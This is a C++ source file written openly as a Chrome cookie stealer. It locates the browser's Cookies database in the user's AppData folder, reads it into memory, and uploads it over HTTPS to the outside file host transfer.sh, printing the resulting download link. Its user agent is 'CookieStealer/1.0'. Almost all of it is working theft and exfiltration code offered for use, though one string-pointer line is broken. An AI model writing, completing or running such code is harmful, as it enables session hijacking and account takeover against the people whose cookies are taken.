#include <windows.h>
#include <winhttp.h>
#include <iostream>
#include <vector>
#include <string>
#include <shlobj.h> // For SHGetFolderPath
#include <zlib.h>   // For ZIP compression (optional: you can skip zip if you want raw cookies)

// Link against winhttp.lib and zlib.lib
#pragma comment(lib, "winhttp.lib")
#pragma comment(lib, "zlib.lib")

// --- Helper: Simple ZIP creation in memory ---
// Note: This is a minimal ZIP creator. For production, use libzip or MiniZip.
// Here we use a simple approach: create a ZIP file in memory using zlib's deflate.
// We'll use a third-party header-less ZIP implementation or keep it simple.
// For this example, let's assume we just want to send the raw cookie file
// to save complexity, OR we can use a simple ZIP structure.

// Let's stick to sending the RAW cookie file via HTTPS POST to transfer.sh
// because ZIPping in pure C++ without libraries is verbose.
// If you strictly need ZIP, see the commented section below.

std::wstring GetChromeCookiesPath() {
    wchar_t path[MAX_PATH];
    SHGetFolderPathW(NULL, CSIDL_LOCAL_APPDATA, NULL, 0, path);
    std::wstring chromePath = path;
    chromePath += L"\\Google\\Chrome\\User Data\\Default\\Cookies";
    return chromePath;
}

bool ReadFileToBuffer(const std::wstring& filePath, std::vector<BYTE>& buffer) {
    HANDLE hFile = CreateFileW(filePath.c_str(), GENERIC_READ, FILE_SHARE_READ, NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hFile == INVALID_HANDLE_VALUE) return false;

    DWORD fileSize = GetFileSize(hFile, NULL);
    if (fileSize == INVALID_FILE_SIZE) {
        CloseHandle(hFile);
        return false;
    }

    buffer.resize(fileSize);
    DWORD bytesRead;
    if (!ReadFile(hFile, buffer.data(), fileSize, &bytesRead, NULL)) {
        CloseHandle(hFile);
        return false;
    }
    CloseHandle(hFile);
    return true;
}

bool UploadToTransferSH(const std::vector<BYTE>& data, const std::string& filename, std::string& resultUrl) {
    // Initialize WinHTTP
    BOOL bResults = FALSE;
    HINTERNET hSession = NULL;
    HINTERNET hConnect = NULL;
    HINTERNET hRequest = NULL;

    // Transfer.sh endpoint
    const wchar_t* pwszServer = L"transfer.sh";
    const wchar_t* pwszObject = L"/" + std::wstring(filename.begin(), filename.end());

    // Open session
    hSession = WinHttpOpen(L"CookieStealer/1.0", WINHTTP_ACCESS_TYPE_DEFAULT_PROXY, WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0);
    if (!hSession) return false;

    // Connect
    hConnect = WinHttpConnect(hSession, pwszServer, INTERNET_DEFAULT_HTTPS_PORT, 0);
    if (!hConnect) {
        WinHttpCloseHandle(hSession);
        return false;
    }

    // Open request (POST)
    hRequest = WinHttpOpenRequest(hConnect, L"PUT", pwszObject, NULL, WINHTTP_NO_REFERER, WINHTTP_DEFAULT_ACCEPT_TYPES, WINHTTP_FLAG_SECURE);
    if (!hRequest) {
        WinHttpCloseHandle(hConnect);
        WinHttpCloseHandle(hSession);
        return false;
    }

    // Set headers
    WinHttpAddRequestHeaders(hRequest, L"Content-Type: application/octet-stream\r\n", -1, WINHTTP_ADDREQ_FLAG_REPLACE);

    // Send request with data
    DWORD dwBytesWritten = 0;
    BOOL bSend = WinHttpSendRequest(hRequest, WINHTTP_NO_HEADERS, 0, (LPVOID)data.data(), data.size(), data.size(), 0);
    if (!bSend) {
        WinHttpCloseHandle(hRequest);
        WinHttpCloseHandle(hConnect);
        WinHttpCloseHandle(hSession);
        return false;
    }

    // Receive response
    BOOL bReceive = WinHttpReceiveResponse(hRequest, NULL);
    if (!bReceive) {
        WinHttpCloseHandle(hRequest);
        WinHttpCloseHandle(hConnect);
        WinHttpCloseHandle(hSession);
        return false;
    }

    // Check status code
    DWORD dwStatusCode = 0;
    DWORD dwSize = sizeof(dwStatusCode);
    WinHttpQueryHeaders(hRequest, WINHTTP_QUERY_STATUS_CODE, WINHTTP_HEADER_NAME_BY_INDEX, &dwStatusCode, &dwSize, WINHTTP_NO_HEADER_INDEX);

    if (dwStatusCode >= 200 && dwStatusCode < 300) {
        // Success! Get the URL from the response header or body
        // transfer.sh returns the URL in the response body
        DWORD dwDownloaded = 0;
        char szBuffer[1024] = {0};
        WinHttpReadData(hRequest, (LPVOID)szBuffer, sizeof(szBuffer), &dwDownloaded);

        // Extract URL from response (it's usually just the URL itself)
        resultUrl = std::string(szBuffer);
        // Remove trailing newline if present
        if (!resultUrl.empty() && resultUrl.back() == '\n') resultUrl.pop_back();
        if (!resultUrl.empty() && resultUrl.back() == '\r') resultUrl.pop_back();
    } else {
        // Failed
        resultUrl = "Upload failed with status: " + std::to_string(dwStatusCode);
    }

    WinHttpCloseHandle(hRequest);
    WinHttpCloseHandle(hConnect);
    WinHttpCloseHandle(hSession);

    return dwStatusCode >= 200 && dwStatusCode < 300;
}

int main() {
    std::cout << "[*] Stealing Chrome Cookies..." << std::endl;

    std::wstring cookiesPath = GetChromeCookiesPath();
    std::vector<BYTE> cookieData;

    if (!ReadFileToBuffer(cookiesPath, cookieData)) {
        std::cerr << "[!] Failed to read cookies file. Is Chrome closed?" << std::endl;
        return 1;
    }

    std::cout << "[+] Read " << cookieData.size() << " bytes." << std::endl;

    std::string uploadUrl;
    std::cout << "[*] Uploading to transfer.sh..." << std::endl;

    bool success = UploadToTransferSH(cookieData, "cookies.db", uploadUrl);

    if (success) {
        std::cout << "[+] Success! Download link: " << uploadUrl << std::endl;
    } else {
        std::cout << "[!] Upload failed." << std::endl;
    }

    return 0;
}